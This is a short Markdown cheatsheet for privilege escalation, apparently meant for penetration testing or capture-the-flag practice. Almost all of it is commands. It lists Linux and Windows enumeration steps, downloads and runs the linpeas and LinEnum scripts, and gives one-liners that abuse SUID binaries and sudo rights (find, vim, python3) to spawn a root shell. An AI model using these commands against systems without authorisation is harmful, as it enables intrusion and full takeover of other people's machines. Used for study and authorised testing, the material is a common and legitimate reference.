# ⬆️ Privilege Escalation Cheatsheet

## Linux Enumeration
```bash
id && whoami
uname -a                              # Kernel version
cat /etc/os-release
sudo -l                               # Sudo permissions
find / -perm -u=s -type f 2>/dev/null # SUID binaries
cat /etc/crontab                      # Cron jobs
env                                   # Environment variables
cat /etc/passwd | grep -v nologin
ls -la /home/
```

## Automated Tools
```bash
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh && ./linpeas.sh

# LinEnum
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
```

## SUID Exploitation (GTFOBins)
```bash
# Find SUID
find / -perm -u=s -type f 2>/dev/null

# Common exploitable SUIDs
/usr/bin/find . -exec /bin/sh -p \; -quit
/usr/bin/vim -c ':!/bin/sh'
/usr/bin/python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

## Sudo Exploitation
```bash
sudo -l                               # List sudo permissions
sudo /usr/bin/vim -c ':!/bin/bash'    # If vim allowed
sudo /usr/bin/python3 -c 'import os; os.system("/bin/bash")'
```

## Windows Enumeration
```powershell
whoami /priv                          # Privileges
net user                              # Users
net localgroup administrators         # Admin group
systeminfo                            # System info
wmic qfe list brief                   # Patches
sc query state=all                    # Services
```
